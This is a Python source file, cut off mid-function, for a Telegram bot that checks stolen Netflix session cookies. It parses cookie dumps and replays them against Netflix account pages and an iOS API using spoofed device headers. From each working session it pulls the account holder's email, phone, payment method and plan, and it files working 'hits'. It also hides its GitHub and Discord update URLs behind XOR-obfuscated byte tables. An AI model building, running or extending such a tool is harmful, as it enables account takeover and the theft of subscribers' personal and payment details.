#!/usr/bin/env python3
"""
Netflix Cookie Checker — Telegram bot (single-file build).

Structure:
  [ bot imports ]  [ CHECKER SOURCE ]  [ BOT LAYER ]  [ entrypoint ]

Direct mode, Singapore egress. Hit files hold the cookie block only.
"""

# ---------------- extra imports for the bot layer ----------------
import asyncio
import logging
import sqlite3
import time
import uuid
import zipfile
from http.server import BaseHTTPRequestHandler, HTTPServer

from dotenv import load_dotenv
from telegram import (
    BotCommand,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    LinkPreviewOptions,
    Update,
)
from telegram.constants import ParseMode
from telegram.ext import (
    ApplicationBuilder,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)
# ----------------------------------------------------------------

import copy
import html
import json
import os
import queue
import random
import re
import shutil
import string
import sys
import threading
import unicodedata
from datetime import datetime, timedelta, timezone
from urllib.parse import quote

import requests
from urllib3.exceptions import InsecureRequestWarning

# ======================================================================
# BEGIN CHECKER SOURCE
# ======================================================================

DEFAULT_CONFIG = {
    "txt_fields": {
        "name": True, "email": True, "max_streams": True, "plan_price": True,
        "plan": True, "country": True, "member_since": True, "next_billing": True,
        "extra_members": True, "payment_method": True, "card": False, "phone": False,
        "quality": True, "hold_status": True, "email_verified": False,
        "membership_status": True, "profiles": True, "user_guid": False,
    },
    "nftoken": "both",
    "add_emojis": "webhook",
    "notifications": {"telegram": {"enabled": True, "bot_token": "", "chat_id": "", "mode": "full", "plans": "premium"}},
    "display": {"mode": "full"},
    "retries": {"error_proxy_attempts": 3, "nftoken_attempts": 1},
    "performance": {"request_timeout_seconds": 20, "fallback_account_page": True, "retry_incomplete_info": True, "nftoken_for_free": False},
}
DEFAULT_JSON_CONFIG = json.dumps(DEFAULT_CONFIG, indent=4, ensure_ascii=False)

def load_config():
    config_path = "config.json"
    if os.path.exists(config_path):
        try:
            with open(config_path, "r", encoding="utf-8") as f:
                user_config = json.load(f)
            return merge_config(DEFAULT_CONFIG, user_config), config_path
        except Exception as e:
            print(f"Warning: Failed to load config.json ({e}). Creating new default.")
            with open(config_path, "w", encoding="utf-8") as f:
                f.write(DEFAULT_JSON_CONFIG)
            return copy.deepcopy(DEFAULT_CONFIG), config_path
    else:
        with open(config_path, "w", encoding="utf-8") as f:
            f.write(DEFAULT_JSON_CONFIG)
        return copy.deepcopy(DEFAULT_CONFIG), config_path

def merge_config(default_cfg, user_cfg):
    merged = copy.deepcopy(default_cfg)
    if not isinstance(user_cfg, dict):
        return merged
    for key, value in user_cfg.items():
        if key in merged and isinstance(merged[key], dict) and isinstance(value, dict):
            merged[key] = merge_config(merged[key], value)
        else:
            merged[key] = value
    return merged

def print_config_summary(config, config_source):
    print(f"config: {config_source}")

# ----------------------------------------------------------------------
# Hidden text decoding
# ----------------------------------------------------------------------
def _decode_hidden_text(values):
    return "".join(chr(value ^ _pull_bias()) for value in values)

def _stitch_hidden(slot):
    merged = []
    for provider in (_noise_floor, _window_cache, _frame_index):
        for block in provider(slot):
            merged.extend(block)
    return _decode_hidden_text(merged)

def _pull_bias():
    return sum((11, 7, 5))

_NOISE_FLOOR_MAP = {
    53: ((127, 99, 99, 103, 100, 45, 56, 56, 112, 126),),
    73: ((127, 99, 122),),
    29: (
        (127, 99, 99, 103, 100, 45, 56, 56, 112, 126, 99, 127, 98, 117, 57, 116, 120, 122),
        (56, 127, 118, 101, 100, 127, 126, 99, 124, 118, 122, 117, 120, 125),
    ),
    59: ((127, 99, 99, 103, 100, 45, 56, 56, 118, 103, 126, 57),),
    79: ((66, 103, 115, 118, 99, 114),),
    89: ((83, 120, 96, 121, 123, 120, 118, 115),),
    47: ((127, 99, 99, 103, 100, 45, 56, 56, 115, 126),),
    97: ((83, 120, 96, 121, 123, 120, 118, 115),),
}
def _noise_floor(slot):
    return _NOISE_FLOOR_MAP.get(slot, ())

_WINDOW_CACHE_MAP = {
    53: ((99, 127, 98, 117, 57, 116, 120, 122, 56),),
    73: ((123, 72, 98),),
    29: ((56, 89, 114, 99, 113, 123, 126, 111, 58, 84, 120, 120, 124, 126, 114),),
    59: ((112, 126, 99, 127, 98, 117, 57, 116, 120, 122, 56, 101, 114, 103),),
    79: ((55, 118, 97, 118, 126, 123, 118, 117),),
    83: ((55, 58),),
    89: ((55, 113, 101, 120, 122, 55, 80, 126),),
    47: ((100, 116, 120, 101, 115, 57, 112, 112, 56, 83),),
    97: ((55, 113, 101, 120, 122, 55, 83, 126),),
}
def _window_cache(slot):
    return _WINDOW_CACHE_MAP.get(slot, ())

_FRAME_INDEX_MAP = {
    59: ((120, 100, 56),),
    61: ((56, 101, 114, 123, 114, 118, 100, 114, 100, 56, 123, 118, 99, 114, 100, 99),),
    67: ((118, 103, 103, 123, 126, 116, 118, 99, 126, 120, 121, 56, 97, 121, 115, 57, 112, 126, 99, 127, 98, 117, 60, 125, 100, 120, 121),),
    71: ((89, 114, 99, 113, 123, 126, 111, 84, 127, 114, 116, 124, 114, 101, 56),),
    73: ((101, 123),),
    79: ((123, 114, 45, 55, 97),),
    83: ((41, 55),),
    89: ((99, 95, 98, 117, 55, 45, 55),),
    29: ((58, 84, 127, 114, 116, 124, 114, 101),),
    47: ((78, 93, 81, 82, 46, 121, 98, 34, 79),),
    97: ((100, 116, 120, 101, 115, 45, 55),),
}
def _frame_index(slot):
    return _FRAME_INDEX_MAP.get(slot, ())

# ----------------------------------------------------------------------
# Version helpers
# ----------------------------------------------------------------------
def parse_version_parts(value):
    cleaned = str(value or "").strip().lower().lstrip("v")
    parts = []
    for part in cleaned.split("."):
        match = re.match(r"(\d+)", part)
        parts.append(int(match.group(1)) if match else 0)
    while len(parts) < 3:
        parts.append(0)
    return tuple(parts)

def is_newer_version(current_version, latest_version):
    current_parts = parse_version_parts(current_version)
    latest_parts = parse_version_parts(latest_version)
    max_len = max(len(current_parts), len(latest_parts))
    current_parts += (0,) * (max_len - len(current_parts))
    latest_parts += (0,) * (max_len - len(latest_parts))
    return latest_parts > current_parts

def _resolve_update_endpoints():
    repo_url = _stitch_hidden(29)
    repo_root = _stitch_hidden(53)
    api_prefix = _stitch_hidden(59)
    api_suffix = _stitch_hidden(61)
    accept_value = _stitch_hidden(67)
    agent_prefix = _stitch_hidden(71)
    repo_path = repo_url.replace(repo_root, "", 1).strip("/")
    return {
        "repo_url": repo_url,
        "api_url": f"{api_prefix}{repo_path}{api_suffix}",
        "discord_url": _stitch_hidden(47),
        "accept_value": accept_value,
        "agent_value": f"{agent_prefix}{APP_VERSION}",
    }

def check_for_updates():
    try:
        meta = _resolve_update_endpoints()
        response = requests.get(meta["api_url"], headers={"Accept": meta["accept_value"], "User-Agent": meta["agent_value"]}, timeout=5)
        if response.status_code != 200:
            return
        payload = response.json()
        latest = str(payload.get("tag_name") or payload.get("name") or "").strip()
        if latest and is_newer_version(APP_VERSION, latest):
            print(f"update available: {latest}")
    except Exception:
        return

# ----------------------------------------------------------------------
# Constants
# ----------------------------------------------------------------------
BANNER = r"""
Netflix Cookie Checker
"""
APP_VERSION = "6.0.0"

cookies_folder = "cookies"
failed_folder = "failed"
broken_folder = "broken"
proxy_file = "proxy.txt"

lock = threading.Lock()
guid_lock = threading.Lock()
processed_emails = set()

RESULT_HOOK = None
REASON_COUNTER = {}

NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone", "iosVersion": "15.8.5", "isTablet": "false", "languages": "en-US",
    "locale": "en-US", "maxDeviceWidth": "375", "model": "saget", "modelType": "IPHONE8-1",
    "odpAware": "true", "path": '["account","token","default"]', "pathFormat": "graph",
    "pixelDensity": "2.0", "progressive": "false", "responseFormat": "json",
}
NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Singapore",
}

# Browser navigation headers for the web account pages.
NAV_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
)
ACCOUNT_HEADERS = {
    "User-Agent": NAV_UA,
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "Accept-Language": "en-SG,en-US;q=0.9,en;q=0.8",
    "Accept-Encoding": "identity",
    "Upgrade-Insecure-Requests": "1",
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-Site": "none",
    "Sec-Fetch-User": "?1",
    "Cache-Control": "no-cache",
    "Pragma": "no-cache",
}
ACCOUNT_ENDPOINTS = [
    "https://www.netflix.com/account/membership",
    "https://www.netflix.com/account",
]

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

def clear_screen():
    os.system("cls" if os.name == "nt" else "clear")

def set_console_title(title):
    if os.name == "nt":
        os.system(f"title NetflixChecker - {title}")
    else:
        sys.stdout.write(f"\033]0;{title}\007")
        sys.stdout.flush()

def color_text(text, code, enabled=True):
    return text if not enabled else f"{code}{text}\033[0m"

def create_base_folders():
    for folder in [cookies_folder, failed_folder, broken_folder]:
        os.makedirs(folder, exist_ok=True)
    if not os.path.exists(proxy_file):
        with open(proxy_file, "w", encoding="utf-8") as f:
            f.write("# direct mode\n")

def cleanup_stale_temp_files():
    for root in (failed_folder, broken_folder):
        if not os.path.exists(root):
            continue
        for cur, _, files in os.walk(root):
            for name in files:
                if name.lower().endswith(".tmp"):
                    try:
                        os.remove(os.path.join(cur, name))
                    except Exception:
                        pass

def sanitize_reason_for_filename(reason):
    cleaned = (decode_netflix_value(reason) or "unknown_reason").strip().lower()
    cleaned = re.sub(r"[^a-z0-9]+", "_", cleaned).strip("_")
    return cleaned or "unknown_reason"

def build_reason_filename(original_name, reason):
    base_name, extension = os.path.splitext(original_name)
    trimmed_base = re.sub(r'[<>:"/\\|?*]+', "_", base_name).strip(" .") or "cookie"
    return f"{sanitize_reason_for_filename(reason)}_{trimmed_base}{extension or '.txt'}"

def build_bundle_filename(original_name, bundle_index=1, bundle_total=1):
    if bundle_total <= 1:
        return original_name
    base_name, extension = os.path.splitext(original_name)
    safe_base = re.sub(r'[<>:"/\\|?*]+', "_", base_name).strip(" .") or "cookie"
    return f"{safe_base}__part_{bundle_index}_of_{bundle_total}{extension or '.txt'}"

def build_bundle_display_name(original_name, bundle_index=1, bundle_total=1):
    if bundle_total <= 1:
        return original_name
    return f"{original_name} [{bundle_index}/{bundle_total}]"

def _unique_target(folder, name):
    target = os.path.join(folder, name)
    if os.path.exists(target):
        suffix = "".join(random.choices(string.ascii_uppercase + string.digits, k=5))
        base, ext = os.path.splitext(name)
        target = os.path.join(folder, f"{base}_{suffix}{ext}")
    return target

def move_cookie_with_reason(cookie_path, target_folder, cookie_file, reason):
    if not os.path.exists(cookie_path):
        return
    os.makedirs(target_folder, exist_ok=True)
    shutil.move(cookie_path, _unique_target(target_folder, build_reason_filename(cookie_file, reason)))

def write_cookie_with_reason(target_folder, cookie_file, reason, content):
    os.makedirs(target_folder, exist_ok=True)
    write_text_file_safely(_unique_target(target_folder, build_reason_filename(cookie_file, reason)), content)

def is_plan_allowed_for_notifications(channel_cfg, plan_key):
    plans_value = (channel_cfg or {}).get("plans", "all")
    if plans_value is None:
        return True
    if isinstance(plans_value, str):
        normalized = plans_value.strip().lower()
        if normalized in {"", "all", "*"}:
            return True
        return (plan_key or "").lower() in {i.strip().lower() for i in normalized.split(",") if i.strip()}
    if isinstance(plans_value, (list, tuple, set)):
        allowed = {str(i).strip().lower() for i in plans_value if str(i).strip()}
        return True if not allowed else (plan_key or "").lower() in allowed
    return True

def get_canonical_output_label(plan_key):
    return {
        "premium": "Premium", "standard_with_ads": "Standard With Ads", "standard": "Standard",
        "basic": "Basic", "mobile": "Mobile", "extra_member_premium": "Premium (Extra Member)",
        "free": "Free", "duplicate": "Duplicate", "unknown": "Unknown",
    }.get(plan_key, "Unknown")

def write_text_file_safely(path, content):
    os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
    data = (content if isinstance(content, str) else str(content or "")).encode("utf-8", errors="replace")
    last_error = None
    for _ in range(2):
        try:
            with open(path, "wb") as out_f:
                out_f.write(data)
                out_f.flush()
                try:
                    os.fsync(out_f.fileno())
                except OSError:
                    pass
            if data and os.path.getsize(path) == 0:
                raise IOError("zero-byte output")
            return
        except Exception as exc:
            last_error = exc
            try:
                if os.path.exists(path) and os.path.getsize(path) == 0:
                    os.remove(path)
            except Exception:
                pass
    if last_error is not None:
        raise last_error

def load_proxies():
    proxies = []
    if os.path.exists(proxy_file):
        with open(proxy_file, "r", encoding="utf-8") as f:
            for line in f:
                proxy = _parse_proxy_line(line)
                if proxy:
                    proxies.append(proxy)
    return proxies

def _parse_proxy_line(line):
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    line = re.sub(r"^([a-zA-Z][a-zA-Z0-9+.-]*):/+", r"\1://", line)
    line = re.sub(r"\s+", " ", line).strip()
    url_like = re.match(
        r"^(?P<scheme>https?|socks5h?|socks4a?)://(?:(?P<user>[^:@\s]+):(?P<password>[^@\s]+)@)?"
        r"(?P<host>\[[^\]]+\]|[^:\s]+):(?P<port>\d+)$", line, flags=re.IGNORECASE)
    if url_like:
        d = url_like.groupdict()
        return _build_proxy_dict(d["scheme"].lower(), d["host"], d["port"], d.get("user"), d.get("password"))
    for pattern, order in (
        (r"^(?P<user>[^:@\s]+):(?P<password>[^@\s]+)@(?P<host>\[[^\]]+\]|[^:\s]+):(?P<port>\d+)$", "u"),
        (r"^(?P<host>\[[^\]]+\]|[^:\s]+):(?P<port>\d+)@(?P<user>[^:@\s]+):(?P<password>[^@\s]+)$", "u"),
        (r"^(?P<host>\[[^\]]+\]|[^:\s]+):(?P<port>\d+)$", "h"),
    ):
        m = re.match(pattern, line)
        if m:
            d = m.groupdict()
            if order == "u":
                return _build_proxy_dict("http", d["host"], d["port"], d["user"], d["password"])
            return _build_proxy_dict("http", d["host"], d["port"])
    parts = line.split(":")
    if len(parts) == 4:
        a, b, c, d = parts
        if b.isdigit() and not d.isdigit():
            return _build_proxy_dict("http", a, b, c, d)
        if d.isdigit() and not b.isdigit():
            return _build_proxy_dict("http", c, d, a, b)
    for pattern in (
        r"^(?P<host>\[[^\]]+\]|[^:\s]+):(?P<port>\d+)[\s|;,](?P<user>[^:\s]+):(?P<password>\S+)$",
    ):
        m = re.match(pattern, line)
        if m:
            d = m.groupdict()
            return _build_proxy_dict("http", d["host"], d["port"], d["user"], d["password"])
    return None

def _build_proxy_dict(scheme, host, port, user=None, password=None):
    host = host.strip().strip("[]")
    url = f"{scheme}://{user}:{password}@{host}:{port}" if user and password else f"{scheme}://{host}:{port}"
    return {"http": url, "https": url}

# ----------------------------------------------------------------------
# Cookie extraction
# ----------------------------------------------------------------------
LOGIN_REQUIRED_NETFLIX_COOKIES = ("NetflixId",)
OPTIONAL_NETFLIX_COOKIES = ("SecureNetflixId", "nfvdid", "OptanonConsent")
ALL_NETFLIX_COOKIE_NAMES = set(LOGIN_REQUIRED_NETFLIX_COOKIES + OPTIONAL_NETFLIX_COOKIES)
CANONICAL_NETFLIX_COOKIE_NAMES = {name.lower(): name for name in ALL_NETFLIX_COOKIE_NAMES}

def is_netflix_domain(domain):
    normalized = str(domain or "").strip()
    if normalized.startswith("#HttpOnly_"):
        normalized = normalized[len("#HttpOnly_"):]
    return "netflix." in normalized.lower()

def canonicalize_netflix_cookie_name(name):
    normalized = str(name or "").strip()
    return CANONICAL_NETFLIX_COOKIE_NAMES.get(normalized.lower(), normalized)

def has_required_netflix_cookies(cookie_dict):
    return isinstance(cookie_dict, dict) and all(
        decode_netflix_value(cookie_dict.get(n)) for n in LOGIN_REQUIRED_NETFLIX_COOKIES
    )

def is_netflix_cookie_entry(domain, name):
    return canonicalize_netflix_cookie_name(name) in ALL_NETFLIX_COOKIE_NAMES or is_netflix_domain(domain)

def split_netscape_cookie_columns(line):
    stripped = line.strip()
    if not stripped:
        return []
    if stripped.startswith("#") and not stripped.startswith("#HttpOnly_"):
        return []
    if stripped.startswith("#HttpOnly_"):
        stripped = stripped[len("#HttpOnly_"):]
    if not stripped:
        return []
    parts = stripped.split("\t")
    if len(parts) >= 7:
        return parts[:6] + ["\t".join(parts[6:])]
    parts = re.split(r"\s+", stripped, maxsplit=6)
    return parts if len(parts) >= 7 else []

def is_netscape_cookie_line(line):
    parts = split_netscape_cookie_columns(line)
    return (
        len(parts) >= 7
        and parts[1].upper() in ("TRUE", "FALSE")
        and parts[3].upper() in ("TRUE", "FALSE")
        and re.match(r"^-?\d+(?:\.\d+)?$", parts[4].strip()) is not None
    )

def build_netscape_cookie_entry(domain, tail_match, path, secure, expires, name, value, position):
    normalized_expires = str(expires or 0).strip()
    if re.fullmatch(r"-?\d+\.\d+", normalized_expires):
        try:
            normalized_expires = str(int(float(normalized_expires)))
        except Exception:
            pass
    return {
        "domain": str(domain or "").replace("#HttpOnly_", "", 1),
        "tail_match": "TRUE" if str(tail_match).upper() == "TRUE" else "FALSE",
        "path": str(path or "/"),
        "secure": "TRUE" if str(secure).upper() == "TRUE" else "FALSE",
        "expires": normalized_expires or "0",
        "name": canonicalize_netflix_cookie_name(name),
        "value": str(value or ""),
        "position": position,
    }

def format_netscape_cookie_entry(entry):
    return (f"{entry['domain']}\t{entry['tail_match']}\t{entry['path']}\t{entry['secure']}\t"
            f"{entry['expires']}\t{entry['name']}\t{entry['value']}")

def extract_netscape_cookie_entries(raw_text):
    entries = []
    for index, line in enumerate(raw_text.splitlines()):
        if not is_netscape_cookie_line(line):
            continue
        parts = split_netscape_cookie_columns(line)
        name = canonicalize_netflix_cookie_name(parts[5])
        if not is_netflix_cookie_entry(parts[0], name):
            continue
        entries.append(build_netscape_cookie_entry(parts[0], parts[1], parts[2], parts[3], parts[4], name, parts[6], index))
    return entries

def extract_json_cookie_entries(content):
    try:
        json_data = json.loads(content)
    except Exception:
        return []
    if isinstance(json_data, dict):
        json_data = json_data.get("cookies") or json_data.get("items") or [json_data]
    if not isinstance(json_data, list):
        return []
    entries = []
    for index, cookie in enumerate(json_data):
        if not isinstance(cookie, dict):
            continue
        name = canonicalize_netflix_cookie_name(cookie.get("name", ""))
        if not is_netflix_cookie_entry(cookie.get("domain", ""), name):
            continue
        entries.append(build_netscape_cookie_entry(
            cookie.get("domain", ""), "TRUE" if str(cookie.get("domain", "")).startswith(".") else "FALSE",
            cookie.get("path", "/"), "TRUE" if cookie.get("secure", False) else "FALSE",
            cookie.get("expirationDate", cookie.get("expiration", 0)), name, cookie.get("value", ""), index))
    return entries

def extract_raw_cookie_entries(raw_text):
    pattern = re.compile(
        rf"(?:['\"])?(?P<name>{'|'.join(sorted((re.escape(n) for n in ALL_NETFLIX_COOKIE_NAMES), key=len, reverse=True))})(?:['\"])?"
        r"\s*(?:=|:)\s*(?P<value>\"[^\"]*\"|'[^']*'|[^;\s]+)", re.IGNORECASE)
    entries = []
    for index, match in enumerate(pattern.finditer(raw_text)):
        name = canonicalize_netflix_cookie_name(match.group("name"))
        value = match.group("value")
        if len(value) >= 2 and value[0] == value[-1] and value[0] in {"'", '"'}:
            value = value[1:-1]
        else:
            value = value.rstrip(",")
        entries.append(build_netscape_cookie_entry(
            ".netflix.com", "TRUE", "/", "TRUE" if name == "SecureNetflixId" else "FALSE", "0", name, value, index))
    return entries

def build_cookie_bundles_from_entries(entries):
    if not entries:
        return []
    by_name = {}
    for entry in entries:
        if entry.get("name"):
            by_name.setdefault(entry["name"], []).append(entry)
    if not by_name:
        return []
    count = len(by_name.get("NetflixId", [])) or max(len(v) for v in by_name.values())
    bundles = []
    for index in range(count):
        selected = []
        for name_entries in by_name.values():
            if index < len(name_entries):
                selected.append(name_entries[index])
            elif len(name_entries) == 1:
                selected.append(name_entries[0])
        if not selected:
            continue
        selected.sort(key=lambda item: item.get("position", 0))
        text = "\n".join(format_netscape_cookie_entry(e) for e in selected)
        bundles.append({"index": index + 1, "total": count, "netscape_text": text, "cookies": cookies_dict_from_netscape(text)})
    return bundles

def cookies_dict_from_netscape(netscape_text):
    cookies = {}
    for line in netscape_text.splitlines():
        parts = split_netscape_cookie_columns(line)
        if len(parts) >= 7 and is_netflix_cookie_entry(parts[0], parts[5]):
            cookies[canonicalize_netflix_cookie_name(parts[5])] = parts[6]
    return cookies

def apply_cookies(session, netscape_text):
    """Set cookies with real domain/path/secure so the browser flow accepts them."""
    for line in netscape_text.splitlines():
        parts = split_netscape_cookie_columns(line)
        if len(parts) < 7:
            continue
        name = canonicalize_netflix_cookie_name(parts[5])
        if not name:
            continue
        try:
            session.cookies.set(
                name, parts[6],
                domain=parts[0] or ".netflix.com",
                path=parts[2] or "/",
                secure=str(parts[3]).upper() == "TRUE",
            )
        except Exception:
            session.cookies.set(name, parts[6], domain=".netflix.com", path="/")

def extract_netflix_cookie_bundles(content):
    for extractor in (extract_json_cookie_entries, extract_netscape_cookie_entries, extract_raw_cookie_entries):
        bundles = build_cookie_bundles_from_entries(extractor(content))
        if bundles:
            return bundles
    return []

def extract_netflix_cookie_text(content):
    bundles = extract_netflix_cookie_bundles(content)
    return bundles[0]["netscape_text"] if bundles else ""

def _decode_unicode_escape(match):
    try:
        return chr(int(match.group(1), 16))
    except Exception:
        return match.group(0)

def decode_netflix_value(value):
    if value is None:
        return None
    cleaned = html.unescape(str(value))
    for source, target in {"\\x20": " ", "\\u00A0": " ", "\\u00a0": " ", "&nbsp;": " ", "u00A0": " "}.items():
        cleaned = cleaned.replace(source, target)
    cleaned = cleaned.replace("\\/", "/").replace('\\"', '"').replace("\\n", " ").replace("\\t", " ")
    for _ in range(3):
        previous = cleaned
        cleaned = re.sub(r"\\u([0-9a-fA-F]{4})", _decode_unicode_escape, cleaned)
        cleaned = re.sub(r"\\x([0-9a-fA-F]{2})", _decode_unicode_escape, cleaned)
        cleaned = re.sub(r"(?<!\\)\bu([0-9a-fA-F]{4})(?![0-9a-fA-F])", _decode_unicode_escape, cleaned)
        cleaned = cleaned.replace("\\\\", "\\")
        if cleaned == previous:
            break
    cleaned = re.sub(r"(?<=[A-Za-z])\s+(?=[^\x00-\x7F])", "", cleaned)
    return re.sub(r"\s+", " ", cleaned).strip() or None

def extract_first_match(response_text, patterns, flags=0):
    for pattern in patterns:
        match = re.search(pattern, response_text, flags)
        if match:
            return decode_netflix_value(match.group(1))
    return None

def parse_boolean_value(value):
    if isinstance(value, bool):
        return value
    if isinstance(value, (int, float)):
        return True if value == 1 else False if value == 0 else None
    if isinstance(value, dict):
        for key in ("value", "isUserOnHold", "holdStatus", "isOnHold", "pastDue", "isPastDue", "isVerified", "verified"):
            if key in value:
                parsed = parse_boolean_value(value.get(key))
                if parsed is not None:
                    return parsed
        return None
    cleaned = decode_netflix_value(value)
    if cleaned is None:
        return None
    lowered = str(cleaned).strip().lower()
    return True if lowered in {"true", "yes", "1", "on"} else False if lowered in {"false", "no", "0", "off"} else None

def format_boolean_label(value):
    parsed = parse_boolean_value(value)
    return "Yes" if parsed is True else "No" if parsed is False else None

def extract_bool_value(response_text, patterns):
    value = extract_first_match(response_text, patterns, re.IGNORECASE)
    if value is None:
        return None
    return format_boolean_label(value) or value

def extract_profile_names(response_text):
    names = []
    for pattern in (r'"profileName"\s*:\s*"([^"]+)"',
                    r'"profileName"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"'):
        for found in re.findall(pattern, response_text, re.DOTALL):
            decoded = decode_netflix_value(found)
            if decoded and decoded not in names:
                names.append(decoded)
    for match in re.finditer(r'"__typename"\s*:\s*"Profile"', response_text):
        name_match = re.search(r'"name"\s*:\s*"([^"]+)"', response_text[match.start():match.start() + 1200])
        if name_match:
            decoded = decode_netflix_value(name_match.group(1))
            if decoded and decoded not in names:
                names.append(decoded)
    return ", ".join(names) if names else None

def merge_info(primary, fallback):
    merged = dict(fallback or {})
    for key, value in (primary or {}).items():
        if value not in (None, "", [], {}):
            merged[key] = value
    return merged

def has_complete_account_info(info):
    if not info:
        return False
    return all(info.get(f) and info.get(f) != "null"
               for f in ("countryOfSignup", "membershipStatus", "localizedPlanName", "maxStreams", "videoQuality"))

def extract_info_from_graphql_payload(response_text):
    try:
        payload = json.loads(response_text)
    except Exception:
        return {}
    data = (payload or {}).get("data") if isinstance(payload, dict) else None
    if not isinstance(data, dict):
        return {}
    growth_account = data.get("growthAccount") or {}
    current_profile = data.get("currentProfile") or {}
    current_plan = ((growth_account.get("currentPlan") or {}).get("plan") or {})
    next_plan = ((growth_account.get("nextPlan") or {}).get("plan") or {})
    next_billing = growth_account.get("nextBillingDate") or {}
    hold_meta = growth_account.get("growthHoldMetadata") or {}
    local_phone = growth_account.get("growthLocalizablePhoneNumber") or {}
    raw_phone = local_phone.get("rawPhoneNumber") or {}
    payment_methods = growth_account.get("growthPaymentMethods") or []
    payment_method = payment_methods[0] if payment_methods and isinstance(payment_methods[0], dict) else {}
    payment_logo = (payment_method.get("paymentOptionLogo") or {}).get("paymentOptionLogo")
    payment_typename = str(payment_method.get("__typename") or "")
    payment_display_text = decode_netflix_value(payment_method.get("displayText"))
    profiles = growth_account.get("profiles") or []
    phone_digits = phone_verified_graphql = phone_country_code = None
    if isinstance(raw_phone, dict):
        digits_obj = raw_phone.get("phoneNumberDigits") or {}
        phone_digits = digits_obj.get("value") if isinstance(digits_obj, dict) else raw_phone.get("phoneNumberDigits")
        phone_verified_graphql = raw_phone.get("isVerified")
        phone_country_code = raw_phone.get("countryCode")
    else:
        phone_digits = raw_phone

    def _growth_email(profile_obj):
        if not isinstance(profile_obj, dict):
            return None, None
        growth_email = profile_obj.get("growthEmail") or {}
        email_obj = growth_email.get("email") or {}
        return (email_obj.get("value") if isinstance(email_obj, dict) else None), growth_email.get("isVerified")

    email_value, email_verified = _growth_email(current_profile)
    if not email_value:
        for profile in profiles:
            email_value, email_verified = _growth_email(profile)
            if email_value:
                break
    profile_names = []
    for profile in profiles:
        if isinstance(profile, dict):
            name = decode_netflix_value(profile.get("name"))
            if name and name not in profile_names:
                profile_names.append(name)
    feature_types = []
    for plan_obj in (current_plan, next_plan):
        for feature in (plan_obj.get("availableFeatures") or []):
            if isinstance(feature, dict) and feature.get("type"):
                feature_types.append(str(feature["type"]).upper())

    def _first_boolean_label(*candidates):
        for candidate in candidates:
            labeled = format_boolean_label(candidate)
            if labeled is not None:
                return labeled
        return None

    def _extract_price_value(plan_obj):
        if not isinstance(plan_obj, dict):
            return None
        for key in ("priceDisplay", "displayPrice", "formattedPrice", "formattedPlanPrice", "planPriceDisplay"):
            decoded = decode_netflix_value(plan_obj.get(key))
            if decoded:
                return decoded
        price_obj = plan_obj.get("price")
        if isinstance(price_obj, dict):
            for key in ("displayValue", "formatted", "formattedPrice", "displayPrice", "value", "amountDisplay"):
                decoded = decode_netflix_value(price_obj.get(key))
                if decoded:
                    return decoded
        return None

    hold_status = _first_boolean_label(
